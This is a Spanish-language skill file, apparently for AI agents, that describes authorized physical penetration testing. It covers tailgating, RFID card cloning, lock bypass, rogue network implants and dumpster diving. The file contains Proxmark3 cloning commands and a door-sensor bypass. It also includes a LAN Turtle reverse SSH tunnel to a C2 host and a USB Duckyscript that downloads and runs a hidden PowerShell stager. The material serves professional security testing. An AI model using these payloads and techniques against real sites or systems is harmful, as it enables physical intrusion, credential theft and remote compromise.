---
name: realizacion-de-evaluacion-de-intrusion-fisica
description: Realiza pruebas de penetración física autorizadas contra instalaciones, salas de servidores y áreas restringidas mediante tailgating, clonación de tarjetas RFID, evasión de cerraduras, despliegue de dispositivos de red no autorizados y evaluación de procedimientos de guardias de seguridad. Úsalo como parte de un ejercicio de red team de alcance completo para evaluar los controles de seguridad física y su ruta hacia el acceso a la red, siempre bajo autorización firmada por el cliente.
domain: cybersecurity
subdomain: red-teaming
tags:
- seguridad-fisica
- red-team
- tailgating
- clonacion-de-tarjetas
- ganzuado-de-cerraduras
- rfid
- pentest-fisico
d3fend_techniques:
- Platform Hardening
- Hardware Component Inventory
- Electromagnetic Radiation Hardening
- RF Shielding
- Asset Inventory
nist_csf:
- ID.RA-01
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1027
---

# Realización de evaluación de intrusión física

## Descripción general

Una evaluación de intrusión física analiza los controles de seguridad física de una organización intentando obtener acceso no autorizado a instalaciones, salas de servidores y áreas restringidas. Esto incluye seguir de cerca a empleados (tailgating), clonar tarjetas de acceso RFID, eludir cerraduras, desplegar dispositivos de red no autorizados y poner a prueba los procedimientos de los guardias de seguridad. Las pruebas de seguridad física son un componente crítico de los ejercicios de red team de alcance completo, ya que a menudo ofrecen la ruta más directa hacia el acceso a la red. MITRE ATT&CK mapea las técnicas de acceso físico bajo T1200 (Hardware Additions) y T1091 (Replication Through Removable Media).

## Cuándo usar

- Al realizar evaluaciones de seguridad que involucren la ejecución de pruebas de intrusión física
- Al seguir procedimientos de respuesta ante incidentes para eventos de seguridad relacionados
- Al ejecutar pruebas de seguridad o actividades de auditoría programadas
- Al validar controles de seguridad mediante pruebas prácticas

## Requisitos previos

- Carta de autorización firmada (llevarla en todo momento durante la evaluación)
- Contacto de emergencia para el equipo de seguridad del cliente (24/7)
- Carta de exención de responsabilidad ("get-out-of-jail") firmada por una autoridad ejecutiva
- Kit de herramientas de pruebas de seguridad física
- Cámara corporal o equipo de documentación
- Materiales de disfraz o identidad de cobertura (uniforme, credencial, portapapeles)

## Mapeo con MITRE ATT&CK

| ID de técnica | Nombre | Táctica |
|---|---|---|
| T1200 | Hardware Additions | Initial Access |
| T1091 | Replication Through Removable Media | Initial Access |
| T1199 | Trusted Relationship | Initial Access |
| T1078 | Valid Accounts | Initial Access |

## Kit de herramientas de pruebas de seguridad física

| Herramienta | Propósito | Costo aproximado |
|---|---|---|
| Proxmark3 RDV4 | Clonación de tarjetas RFID (125kHz/13.56MHz) | $300 |
| Flipper Zero | Análisis de RF multiprotocolo | $170 |
| Juego de ganzúas (Sparrows) | Evasión de cerraduras mecánicas | $35 |
| Herramienta bajo puerta (UDT) | Abrir puertas desde el exterior | $30 |
| Tarjeta deslizante / shove knife | Evasión de pestillo de resorte | $15 |
| LAN Turtle | Implante de red no autorizado | $60 |
| WiFi Pineapple | Punto de acceso inalámbrico no autorizado | $100 |
| Rubber Ducky / Bash Bunny | Inyección de pulsaciones USB | $50-80 |
| Portapapeles + casco + chaleco reflectante | Accesorios de ingeniería social | $20 |
| Cámara corporal | Documentación de evidencias | $50 |

## Técnica 1: Tailgating

El tailgating consiste en seguir a una persona autorizada a través de un punto de entrada protegido sin presentar credenciales.

**Métodos:**
- **Enfoque de manos ocupadas**: Cargar cajas o equipo y pedirle a alguien que sostenga la puerta
- **Regreso de pausa para fumar**: Esperar cerca del área de fumadores y seguir a los empleados de vuelta al interior
- **Repartidor**: Usar uniforme de mensajería y llevar paquetes
- **Hora punta en la entrada**: Entrar durante el cambio de turno o la hora del almuerzo
- **Puertas trabadas**: Observar si los empleados dejan puertas abiertas o bloqueadas

**Contramedidas a evaluar:**
- Torniquetes / esclusas de acceso (mantraps)
- Procedimientos de verificación por parte de guardias de seguridad
- Sistemas de detección de paso múltiple (piggybacking)
- Concientización de seguridad de los empleados

## Técnica 2: Clonación de tarjetas

```bash
# Proxmark3 - Read a low-frequency (125kHz) HID card
proxmark3> lf hid read
# Output: HID Prox TAG ID: 2006xxxxxx - FC: 123 CN: 45678

# Clone to a T5577 blank card
proxmark3> lf hid clone --fc 123 --cn 45678

# Read high-frequency (13.56MHz) MIFARE card
proxmark3> hf mf rdbl --blk 0 -k FFFFFFFFFFFF

# Long-range capture with custom antenna (up to 3 feet)
proxmark3> lf hid read  # with extended antenna

# Flipper Zero - Read and emulate
# RFID > Read > Hold card to Flipper > Save > Emulate
```

**Flujo de ataque de clonación de tarjetas:**
1. Ubicarse cerca del lector de tarjetas (ascensor, entrada de puerta)
2. Leer la tarjeta de forma inalámbrica cuando pase un empleado (ventana de 1 a 3 segundos)
3. Clonar en una tarjeta virgen
4. Usar la tarjeta clonada para acceder a áreas protegidas
5. Documentar a qué áreas se logró acceder

## Técnica 3: Evasión de cerraduras

| Tipo de cerradura | Método de evasión | Dificultad |
|---|---|---|
| Cerradura de pernos (estándar) | Ganzúa, rastrillo o llave bump | Fácil-Media |
| Cerradura de obleas (archivadores) | Ganzúa o llave vibradora | Fácil |
| Cerradura tubular (máquinas expendedoras, servidores) | Herramienta tubular de ganzuado | Fácil |
| Cerradura electrónica (teclado) | Observación directa, cámara térmica | Media |
| Cerradura magnética (mag lock) | Herramienta bajo puerta, evasión de sensor REX | Media |
| Cerradura inteligente (Bluetooth) | Ataque de repetición, explotación de firmware | Difícil |

```bash
# Electronic keypad - thermal imaging after use
# Warmer keys = more recently pressed
# Use FLIR camera to capture heat signatures within 30 seconds

# REX (Request to Exit) sensor bypass
# Insert thin wire or use a can of compressed air to trigger motion sensor
# on the inside of a mag-locked door
```

## Técnica 4: Despliegue de dispositivos no autorizados

```bash
# LAN Turtle - Plug into exposed Ethernet port
# Provides SSH reverse tunnel back to C2 server
# Auto-configures as man-in-the-middle

# Configure LAN Turtle for reverse SSH
# Module: AutoSSH
# Host: c2.redteam.com
# Port: 22
# Remote port: 2222

# WiFi Pineapple - Deploy in common area
# Captures wireless credentials via evil twin attack
# Exfiltrates data over cellular modem

# USB Rubber Ducky - Drop in parking lot or leave on desk
# Payload: Download and execute C2 agent
# Duckyscript:
# DELAY 1000
# GUI r
# DELAY 500
# STRING powershell -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('https://c2.redteam.com/stager.ps1')"
# ENTER
```

## Técnica 5: Inspección de basura (Dumpster Diving)

Revisar contenedores de residuos externos y papeleras de reciclaje en busca de:
- Documentos impresos con información sensible
- Directorios de empleados y organigramas
- Diagramas de red y direcciones IP
- Documentos triturados (evaluación de corte cruzado frente a corte en tiras)
- Hardware desechado (discos duros, unidades USB)

## Metodología de evaluación

### Reconocimiento previo a la evaluación
1. Recorrido del perímetro: identificar todos los puntos de entrada, cámaras y puestos de guardia
2. Observar patrones de los empleados: cambios de turno y horarios de descanso
3. Identificar la tecnología de credenciales (HID, MIFARE, iCLASS)
4. Mapear la cobertura de cámaras y los puntos ciegos
5. Registrar rutas y horarios de patrullaje de los guardias de seguridad

### Fases de ejecución
1. **Perímetro externo**: Cercas, portones y barreras de estacionamiento
2. **Entrada al edificio**: Entrada principal, puertas laterales y muelle de carga
3. **Acceso interno**: Acceso a pisos y controles de ascensores
4. **Áreas restringidas**: Salas de servidores, oficinas ejecutivas y centros de datos
5. **Despliegue de dispositivos**: Implantes de red y dispositivos inalámbricos no autorizados

### Requisitos de documentación
- Marca de tiempo y ubicación para cada intento de acceso
- Fotos o videos de los accesos exitosos
- Ubicaciones de lectores de tarjetas que aceptaron credenciales clonadas
- Puertas abiertas, trabadas u oportunidades de tailgating
- Puertos de red accesibles en áreas públicas
- Evidencia de datos en contenedores de residuos

## Consideraciones éticas y de seguridad

1. **Llevar siempre la carta de autorización**: Estar preparado para identificarse de inmediato en caso de ser confrontado
2. **Nunca forzar la entrada**: Si una técnica daña la propiedad, documentar y omitir
3. **Detención inmediata** si se llama a las fuerzas del orden antes de la desconflictización
4. **Nunca fotografiar personas** sin autorización
5. **Documentar, no explotar**: Tomar fotos como evidencia, sin robar datos reales
6. **La seguridad es primero**: No ingresar a áreas peligrosas ni eludir sistemas de seguridad contra incendios

## Referencias

- ISACA Physical Penetration Testing White Paper (2023)
- ASIS Physical Security Professional (PSP) guidelines
- NIST SP 800-116 Rev. 1: Smart Card PIV guidelines
- Deviant Ollam - Physical Security Assessment methodology
- MITRE ATT&CK T1200: https://attack.mitre.org/techniques/T1200/